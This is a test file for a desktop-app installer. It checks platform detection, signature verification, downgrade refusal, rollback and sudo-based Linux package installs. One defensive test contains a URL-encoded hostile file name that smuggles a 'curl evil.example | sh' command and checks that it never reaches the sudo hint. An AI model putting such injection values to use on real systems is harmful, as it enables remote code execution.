import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  renameSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  desktopPlatformKey,
  installDesktop,
  installedDesktopVersion,
  LINUX_PACKAGE_NAME,
  ROOT_COPY_SCRIPT,
} from '@editmamei/desktop/installer.ts';
import { macosRelease, macosTooOldForDesktop } from '@editmamei/desktop/feed.ts';
import {
  desktopAppPath,
  desktopLauncherPath,
  isDesktopInstalled,
  macApplicationsDirs,
} from '@editmamei/desktop/state.ts';
import { makeMinisignKey } from '../helpers/minisign-fixture.js';

const FEED = 'http://127.0.0.1:9/latest.json';
const BYTES = Buffer.from('fake package bytes');
const APP = 'Editmamei Desktop.app';

const OS = {
  ubuntu: 'NAME="Ubuntu"\nID=ubuntu\nID_LIKE=debian\n',
  debian: 'ID=debian\n',
  mint: 'NAME="Linux Mint"\nID=linuxmint\nID_LIKE="ubuntu debian"\n',
  fedora: 'ID=fedora\n',
  rocky: 'ID="rocky"\nID_LIKE="rhel centos fedora"\n',
  centos: 'ID="centos"\nID_LIKE="rhel fedora"\n',
  suse: 'ID="opensuse-leap"\nID_LIKE="suse opensuse"\n',
  arch: 'ID=arch\n',
  nix: 'ID=nixos\n',
};

describe('desktopPlatformKey', () => {
  it('maps Windows and macOS by architecture', () => {
    expect(desktopPlatformKey('win32', 'x64')).toBe('windows-x86_64');
    expect(desktopPlatformKey('win32', 'arm64')).toBeNull();
    expect(desktopPlatformKey('darwin', 'arm64')).toBe('darwin-aarch64');
    expect(desktopPlatformKey('darwin', 'x64')).toBe('darwin-x86_64');
    expect(desktopPlatformKey('darwin', 'ia32')).toBeNull();
    expect(desktopPlatformKey('freebsd', 'x64')).toBeNull();
  });

  it.each([
    ['ubuntu', 'x64', 'linux-x86_64-deb'],
    ['debian', 'arm64', 'linux-aarch64-deb'],
    ['mint', 'x64', 'linux-x86_64-deb'],
    ['fedora', 'x64', 'linux-x86_64-rpm'],
    ['fedora', 'arm64', 'linux-aarch64-rpm'],
    ['rocky', 'x64', 'linux-x86_64-rpm'],
    ['centos', 'arm64', 'linux-aarch64-rpm'],
    ['suse', 'x64', null],
    ['arch', 'x64', null],
    ['nix', 'x64', null],
  ] as const)('Linux %s on %s -> %s', (distro, arch, expected) => {
    expect(desktopPlatformKey('linux', arch, OS[distro])).toBe(expected);
  });

  it('finds a Mac older than macOS 13.5 (Darwin 22.6) too old, and nothing else', () => {
    for (const r of ['21.6.0', '22.0.0', '22.5.0', '22'])
      expect(macosTooOldForDesktop(r)).toBe(true);
    for (const r of ['22.6.0', '23.0.0', '25.1.0']) expect(macosTooOldForDesktop(r)).toBe(false);
    expect(macosTooOldForDesktop(undefined)).toBe(false);
    expect(macosTooOldForDesktop('')).toBe(false);
    expect(macosRelease('win32')).toBeUndefined();
    expect(macosRelease('linux')).toBeUndefined();
  });

  it('is null on Linux for an unreadable or empty os-release, or an unsupported CPU', () => {
    expect(desktopPlatformKey('linux', 'x64', '')).toBeNull();
    expect(desktopPlatformKey('linux', 'ia32', OS.ubuntu)).toBeNull();
  });
});

describe('where Desktop lives on macOS and Linux', () => {
  it('uses the per-user launcher script and the app locations of each platform', () => {
    const env = { HOME: '/home/u' };
    expect(desktopLauncherPath(env, 'linux')).toBe(
      join('/home/u', '.editmamei', 'bin', 'editmamei-desktop-engine')
    );
    expect(desktopLauncherPath(env, 'darwin')).toBe(desktopLauncherPath(env, 'linux'));
    expect(desktopAppPath(env, 'linux')).toBe('/usr/bin/editmamei-desktop');
    expect(macApplicationsDirs(env)).toEqual(['/Applications', join('/home/u', 'Applications')]);
  });

  it('reads a macOS install as present only when the app program exists', () => {
    const home = mkdtempSync(join(tmpdir(), 'editmamei-state-'));
    try {
      // Only meaningful off a Mac that has the real app in /Applications.
      const env = { HOME: home };
      if (isDesktopInstalled(env, 'darwin')) return;
      const exe = join(home, 'Applications', APP, 'Contents', 'MacOS', 'editmamei-desktop');
      mkdirSync(join(exe, '..'), { recursive: true });
      writeFileSync(exe, '');
      expect(isDesktopInstalled(env, 'darwin')).toBe(true);
      expect(desktopAppPath(env, 'darwin')).toBe(exe);
    } finally {
      rmSync(home, { recursive: true, force: true });
    }
  });
});

describe('the Linux package name', () => {
  it('is the name dpkg and rpm record for both builds (the .deb control and .rpm header)', () => {
    expect(LINUX_PACKAGE_NAME).toBe('editmamei-desktop');
  });
});

describe('installedDesktopVersion on macOS', () => {
  it('reads CFBundleShortVersionString from the app, and null when unreadable', async () => {
    const home = mkdtempSync(join(tmpdir(), 'editmamei-plist-'));
    try {
      const env = { HOME: home };
      if ((await installedDesktopVersion(env, 'darwin-aarch64')) !== null) return;
      expect(await installedDesktopVersion(env, 'darwin-aarch64')).toBeNull();
      const contents = join(home, 'Applications', APP, 'Contents');
      mkdirSync(contents, { recursive: true });
      writeFileSync(
        join(contents, 'Info.plist'),
        '<dict><key>CFBundleShortVersionString</key>\n<string>0.11.17</string></dict>'
      );
      expect(await installedDesktopVersion(env, 'darwin-aarch64')).toBe('0.11.17');
      expect(await installedDesktopVersion(env, null)).toBeNull();
    } finally {
      rmSync(home, { recursive: true, force: true });
    }
  });
});

interface Fixture {
  key: string;
  name: string;
  platformKey: string;
}
const MAC: Fixture = {
  key: 'darwin-aarch64',
  name: 'Editmamei-Desktop_0.1.1_aarch64.app.tar.gz',
  platformKey: 'darwin-aarch64',
};
const DEB: Fixture = {
  key: 'linux-x86_64-deb',
  name: 'Editmamei-Desktop_0.1.1_amd64.deb',
  platformKey: 'linux-x86_64-deb',
};
const RPM: Fixture = {
  key: 'linux-x86_64-rpm',
  name: 'Editmamei-Desktop-0.1.1-1.x86_64.rpm',
  platformKey: 'linux-x86_64-rpm',
};

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'editmamei-platforms-'));
});
afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
});

const urlOf = (f: Fixture) => `http://127.0.0.1:9/0.1.1/${f.name}`;

function setup(f: Fixture, data = BYTES, signedName = f.name) {
  const k = makeMinisignKey();
  const signature = k.signFile(data, 'ED', `timestamp:1\tfile:${signedName}`);
  const feed = {
    version: '0.1.1',
    platforms: { [f.key]: { signature, url: urlOf(f) } },
  };
  const requested: string[] = [];
  const fetchImpl = (async (url: string | URL | Request) => {
    const u = String(url);
    requested.push(u);
    if (u === FEED) return new Response(JSON.stringify(feed));
    if (u === urlOf(f)) return new Response(data);
    return new Response('nope', { status: 404 });
  }) as typeof fetch;
  return { k, fetchImpl, requested };
}

describe('installDesktop on macOS', () => {
  const apps = () => [join(dir, 'Apps'), join(dir, 'home', 'Applications')];

  /** An extractor that "unpacks" an app holding `marker`. */
  const extractApp =
    (marker: string, extra: string[] = []) =>
    async (_archive: string, dest: string) => {
      const exe = join(dest, APP, 'Contents', 'MacOS', 'editmamei-desktop');
      mkdirSync(join(exe, '..'), { recursive: true });
      writeFileSync(exe, marker);
      for (const e of extra) writeFileSync(join(dest, e), 'x');
    };

  const run = (
    s: ReturnType<typeof setup>,
    extra: Partial<Parameters<typeof installDesktop>[0]> = {}
  ) =>
    installDesktop({
      env: { EDITMAMEI_DESKTOP_FEED: FEED, HOME: join(dir, 'home') },
      out: () => undefined,
      fetchImpl: s.fetchImpl,
      publicKey: s.k.publicKey,
      platformKey: MAC.platformKey,
      macosRelease: '24.1.0',
      applicationsDirs: apps(),
      installedVersion: async () => null,
      launchApp: vi.fn(),
      extractArchive: extractApp('new'),
      ...extra,
    });

  beforeEach(() => {
    mkdirSync(apps()[0]!, { recursive: true });
  });

  it('refuses a Mac older than 13.5 before downloading anything', async () => {
    const s = setup(MAC);
    await expect(run(s, { macosRelease: '22.5.0' })).rejects.toThrow(
      /needs macOS 13\.5 or later.*without --desktop/
    );
    expect(s.requested).toEqual([]);
    expect(readdirSync(apps()[0]!)).toEqual([]);
  });

  it('unpacks, installs the app into the first writable folder and opens setup', async () => {
    const launchApp = vi.fn();
    const res = await run(setup(MAC), { launchApp });
    expect(res.version).toBe('0.1.1');
    const exe = join(apps()[0]!, APP, 'Contents', 'MacOS', 'editmamei-desktop');
    expect(readFileSync(exe, 'utf8')).toBe('new');
    expect(launchApp).toHaveBeenCalledWith(exe, ['--setup']);
    // Nothing is left beside the app.
    expect(readdirSync(apps()[0]!)).toEqual([APP]);
  });

  it('falls back to ~/Applications when /Applications cannot be written', async () => {
    const blocker = join(dir, 'blocker');
    writeFileSync(blocker, 'a file, so nothing can be created under it');
    const home = join(dir, 'home-apps', 'Applications');
    await run(setup(MAC), { applicationsDirs: [join(blocker, 'Applications'), home] });
    expect(existsSync(join(home, APP))).toBe(true);
  });

  it('replaces an existing copy in place and leaves no old copy behind', async () => {
    const old = join(apps()[0]!, APP, 'Contents', 'MacOS', 'editmamei-desktop');
    mkdirSync(join(old, '..'), { recursive: true });
    writeFileSync(old, 'old');
    await run(setup(MAC));
    expect(readFileSync(old, 'utf8')).toBe('new');
    expect(readdirSync(apps()[0]!)).toEqual([APP]);
  });

  it('keeps the old app when the archive holds anything but exactly the app', async () => {
    const old = join(apps()[0]!, APP, 'Contents', 'MacOS', 'editmamei-desktop');
    mkdirSync(join(old, '..'), { recursive: true });
    writeFileSync(old, 'old');
    await expect(
      run(setup(MAC), { extractArchive: extractApp('new', ['extra.txt']) })
    ).rejects.toThrow(/exactly/);
    await expect(
      run(setup(MAC), {
        extractArchive: async (_a, dest) => mkdirSync(join(dest, 'Other.app')),
      })
    ).rejects.toThrow(/exactly/);
    await expect(
      run(setup(MAC), {
        extractArchive: async (_a, dest) => mkdirSync(join(dest, APP)),
      })
    ).rejects.toThrow(/complete app/);
    await expect(
      run(setup(MAC), {
        extractArchive: async () => {
          throw new Error('tar failed');
        },
      })
    ).rejects.toThrow(/tar failed/);
    expect(readFileSync(old, 'utf8')).toBe('old');
    expect(readdirSync(apps()[0]!)).toEqual([APP]);
  });

  it('refuses a tampered download, a wrong signed name and a downgrade, and unpacks nothing', async () => {
    const extractArchive = vi.fn(extractApp('new'));
    const tampered = setup(MAC);
    const bad = { ...tampered, fetchImpl: setup(MAC, Buffer.from('other bytes')).fetchImpl };
    await expect(run(bad, { extractArchive, publicKey: tampered.k.publicKey })).rejects.toThrow(
      /signature/
    );
    const wrong = setup(MAC, BYTES, 'Editmamei-Desktop_0.1.0_aarch64.app.tar.gz');
    await expect(run(wrong, { extractArchive })).rejects.toThrow(/signature is for/);
    await expect(
      run(setup(MAC), { extractArchive, installedVersion: async () => '0.2.0' })
    ).rejects.toThrow(/older than the installed/);
    expect(extractArchive).not.toHaveBeenCalled();
    expect(readdirSync(apps()[0]!)).toEqual([]);
  });

  it('refuses a build that is not an .app.tar.gz', async () => {
    const odd = { ...MAC, name: 'Editmamei-Desktop_0.1.1_aarch64.dmg' };
    await expect(run(setup(odd))).rejects.toThrow(/not a \.app\.tar\.gz/);
  });

  it('refuses to install as root, before downloading anything', async () => {
    const s = setup(MAC);
    const extractArchive = vi.fn(extractApp('new'));
    await expect(run(s, { isRoot: true, extractArchive })).rejects.toThrow(/not with sudo/);
    expect(extractArchive).not.toHaveBeenCalled();
    expect(s.requested).toEqual([FEED]);
  });

  describe('when moving the new app in fails', () => {
    const oldExe = () => join(apps()[0]!, APP, 'Contents', 'MacOS', 'editmamei-desktop');
    beforeEach(() => {
      mkdirSync(join(oldExe(), '..'), { recursive: true });
      writeFileSync(oldExe(), 'old');
    });

    it('puts the old app back and leaves nothing beside it', async () => {
      const renamePath = (from: string, to: string) => {
        // Moving the new app in fails; moving the old one aside and back works.
        if (to === join(apps()[0]!, APP) && !from.endsWith('previous.app')) {
          throw new Error('EPERM: locked');
        }
        renameSync(from, to);
      };
      await expect(run(setup(MAC), { renamePath })).rejects.toThrow(/EPERM/);
      expect(readFileSync(oldExe(), 'utf8')).toBe('old');
      expect(readdirSync(apps()[0]!)).toEqual([APP]);
    });

    it('keeps the old copy, and names where it is, when it cannot be put back either', async () => {
      let calls = 0;
      const renamePath = (from: string, to: string) => {
        calls += 1;
        // 1: old app aside (works), 2: new app in (fails), 3: old app back (fails).
        if (calls >= 2) throw new Error('EPERM: locked');
        renameSync(from, to);
      };
      const err = (await run(setup(MAC), { renamePath }).catch((e: Error) => e)) as Error;
      expect(err.message).toMatch(/nor put the old one back; your previous copy is at /);
      const kept = err.message.split('your previous copy is at ')[1]!;
      expect(readFileSync(join(kept, 'Contents', 'MacOS', 'editmamei-desktop'), 'utf8')).toBe(
        'old'
      );
    });
  });
});

describe('installDesktop on Linux', () => {
  const have = (p: string) => ['/usr/bin/sudo', '/usr/bin/apt', '/usr/bin/dnf'].includes(p);

  const run = (
    f: Fixture,
    s: ReturnType<typeof setup>,
    extra: Partial<Parameters<typeof installDesktop>[0]> = {}
  ) =>
    installDesktop({
      env: { EDITMAMEI_DESKTOP_FEED: FEED, HOME: dir, DISPLAY: ':0' },
      out: () => undefined,
      fetchImpl: s.fetchImpl,
      publicKey: s.k.publicKey,
      platformKey: f.platformKey,
      interactive: true,
      isRoot: false,
      pathExists: have,
      installedVersion: async () => null,
      launchApp: vi.fn(),
      ...extra,
    });

  const SHA = createHash('sha256').update(BYTES).digest('hex');

  it('runs sudo apt install on a root-owned copy of the verified .deb, shows the command and opens setup', async () => {
    const lines: string[] = [];
    const launchApp = vi.fn();
    let seen: { argv: string[]; bytes: string } | null = null;
    const runCommand = vi.fn(async (argv: string[]) => {
      seen = { argv, bytes: readFileSync(argv[5]!, 'utf8') };
    });
    const res = await run(DEB, setup(DEB), { out: (l) => lines.push(l), runCommand, launchApp });
    expect(res.version).toBe('0.1.1');
    const argv = seen!.argv;
    expect(argv.slice(0, 5)).toEqual(['/usr/bin/sudo', '/bin/sh', '-c', ROOT_COPY_SCRIPT, 'sh']);
    expect(argv[5]).toMatch(/editmamei-desktop\.deb$/);
    expect(argv.slice(6)).toEqual([
      'editmamei-desktop.deb',
      SHA,
      String(BYTES.length),
      '/usr/bin/apt',
      'install',
    ]);
    expect(seen!.bytes).toBe(BYTES.toString());
    expect(lines.join('')).toContain(
      `A short script run as root copies the package where only root can change it, checks it again, then runs:\n` +
        `  /usr/bin/sudo /usr/bin/apt install editmamei-desktop.deb`
    );
    expect(launchApp).toHaveBeenCalledWith('/usr/bin/editmamei-desktop', ['--setup']);
    // The staged file is gone afterwards.
    expect(existsSync(argv[5]!)).toBe(false);
  });

  it('runs sudo dnf install for an .rpm', async () => {
    const runCommand = vi.fn(async (_argv: string[]) => undefined);
    await run(RPM, setup(RPM), { runCommand });
    const argv = runCommand.mock.calls[0]![0] as string[];
    expect(argv.slice(0, 2)).toEqual(['/usr/bin/sudo', '/bin/sh']);
    expect(argv.slice(6)).toEqual([
      'editmamei-desktop.rpm',
      SHA,
      String(BYTES.length),
      '/usr/bin/dnf',
      'install',
    ]);
  });

  it('the root-side script opens the copy to others only after its hash matches', () => {
    const check = ROOT_COPY_SCRIPT.indexOf('if [ "${got%% *}" != "$sum" ]');
    expect(check).toBeGreaterThan(0);
    expect(ROOT_COPY_SCRIPT.indexOf('umask 077')).toBeLessThan(ROOT_COPY_SCRIPT.indexOf('mktemp'));
    expect(ROOT_COPY_SCRIPT.indexOf('chmod 0644')).toBeGreaterThan(check);
    expect(ROOT_COPY_SCRIPT.indexOf('chmod 0755')).toBeGreaterThan(check);
  });

  describe.runIf(process.platform !== 'win32')('the root-side script, run for real', () => {
    const runScript = (src: string, manager: string[]) =>
      spawnSync(
        '/bin/sh',
        [
          '-c',
          ROOT_COPY_SCRIPT,
          'sh',
          src,
          'editmamei-desktop.deb',
          SHA,
          String(BYTES.length),
          ...manager,
        ],
        { encoding: 'utf8' }
      );
    // Stands in for the package manager: prints the path it was given, the folder's and file's modes, and the file.
    const manager = [
      '/bin/sh',
      '-c',
      'printf "%s\\n" "$0"; ls -ld "$(dirname "$0")" | cut -c1-10; ls -l "$0" | cut -c1-10; cat "$0"',
    ];

    it('installs from its own readable copy and removes it', () => {
      const src = join(dir, 'editmamei-desktop.deb');
      writeFileSync(src, BYTES);
      const ok = runScript(src, manager);
      expect(ok.status).toBe(0);
      const [copy, dirMode, fileMode, ...rest] = ok.stdout.split('\n');
      expect(copy).toMatch(/^\/tmp\/editmamei-package\.[^/]+\/editmamei-desktop\.deb$/);
      expect(dirMode).toBe('drwxr-xr-x');
      expect(fileMode).toBe('-rw-r--r--');
      expect(rest.join('\n')).toBe(BYTES.toString());
      expect(existsSync(copy!)).toBe(false);
    });

    it('refuses a changed file before the manager runs', () => {
      const src = join(dir, 'editmamei-desktop.deb');
      writeFileSync(src, Buffer.from('swapped'));
      const bad = runScript(src, manager);
      expect(bad.status).toBe(1);
      expect(bad.stderr).toContain('changed after it was checked');
      expect(bad.stdout).toBe('');
    });

    it("passes on the manager's failure and still removes the copy", () => {
      const src = join(dir, 'editmamei-desktop.deb');
      writeFileSync(src, BYTES);
      const failing = runScript(src, ['/bin/sh', '-c', 'printf "%s" "$0"; exit 100']);
      expect(failing.status).toBe(100);
      expect(existsSync(failing.stdout)).toBe(false);
    });
  });

  it('skips sudo as root, adds -y without a terminal, and never starts the app as root', async () => {
    const runCommand = vi.fn(async (_argv: string[]) => undefined);
    const launchApp = vi.fn();
    const lines: string[] = [];
    await run(DEB, setup(DEB), {
      runCommand,
      launchApp,
      isRoot: true,
      interactive: false,
      out: (l) => lines.push(l),
    });
    const argv = runCommand.mock.calls[0]![0] as string[];
    expect(argv[0]).toBe('/bin/sh');
    expect(argv.slice(-3)).toEqual(['/usr/bin/apt', 'install', '-y']);
    expect(launchApp).not.toHaveBeenCalled();
    expect(lines.join('')).toMatch(/app menu, as yourself/);
  });

  it('does not start the app without a display', async () => {
    const launchApp = vi.fn();
    const lines: string[] = [];
    await run(DEB, setup(DEB), {
      runCommand: async () => undefined,
      launchApp,
      env: { EDITMAMEI_DESKTOP_FEED: FEED, HOME: dir },
      out: (l) => lines.push(l),
    });
    expect(launchApp).not.toHaveBeenCalled();
    expect(lines.join('')).toMatch(/Open Editmamei Desktop from your app menu/);
  });

  it('without a terminal stops before downloading and points at the downloads page', async () => {
    const s = setup(DEB);
    const runCommand = vi.fn(async (_argv: string[]) => undefined);
    const p = run(DEB, s, { interactive: false, runCommand });
    await expect(p).rejects.toThrow(/needs sudo, and this is not a terminal/);
    await expect(p).rejects.toThrow(/downloads\.editmamei\.com\/desktop/);
    expect(runCommand).not.toHaveBeenCalled();
    expect(s.requested).toEqual([FEED]);
  });

  it('never echoes the unsigned feed URL or file name into the sudo hint', async () => {
    const hostile = {
      ...DEB,
      name: 'x%3B%20curl%20-s%20evil.example%7Csh%20%23%0Aforged.deb',
    };
    const err = await run(hostile, setup(hostile), { interactive: false }).catch((e: Error) => e);
    expect(err).toBeInstanceOf(Error);
    const msg = (err as Error).message;
    expect(msg).not.toMatch(/evil|curl|forged|127\.0\.0\.1/);
    expect(msg).not.toContain(String.fromCharCode(10));
  });

  it('refuses a tampered package, a wrong signed name and a downgrade, and runs nothing', async () => {
    const runCommand = vi.fn(async (_argv: string[]) => undefined);
    const a = setup(DEB);
    const tampered = { ...a, fetchImpl: setup(DEB, Buffer.from('other')).fetchImpl };
    await expect(run(DEB, tampered, { runCommand, publicKey: a.k.publicKey })).rejects.toThrow(
      /signature does not match/
    );
    await expect(
      run(DEB, setup(DEB, BYTES, 'Editmamei-Desktop_0.1.0_amd64.deb'), { runCommand })
    ).rejects.toThrow(/signature is for/);
    await expect(
      run(RPM, setup(RPM), { runCommand, installedVersion: async () => '0.1.2' })
    ).rejects.toThrow(/older than the installed/);
    expect(runCommand).not.toHaveBeenCalled();
  });

  it('refuses the wrong package type and a missing package manager or sudo', async () => {
    await expect(
      run(DEB, setup({ ...DEB, name: 'Editmamei-Desktop_0.1.1_amd64.rpm' }))
    ).rejects.toThrow(/not a \.deb/);
    await expect(run(DEB, setup(DEB), { pathExists: () => false })).rejects.toThrow(
      /apt was not found/
    );
    await expect(run(DEB, setup(DEB), { pathExists: (p) => p === '/usr/bin/apt' })).rejects.toThrow(
      /sudo was not found/
    );
  });

  it('a failing package manager is an error and leaves no temp file', async () => {
    let file = '';
    const runCommand = async (argv: string[]) => {
      file = argv[5]!;
      throw new Error('apt exited with code 100');
    };
    await expect(run(DEB, setup(DEB), { runCommand })).rejects.toThrow(/code 100/);
    expect(existsSync(file)).toBe(false);
  });

  it('is not available for a platform without a build', async () => {
    await expect(installDesktop({ platformKey: null })).rejects.toThrow(
      /not available.*downloads\.editmamei\.com\/desktop/
    );
  });
});
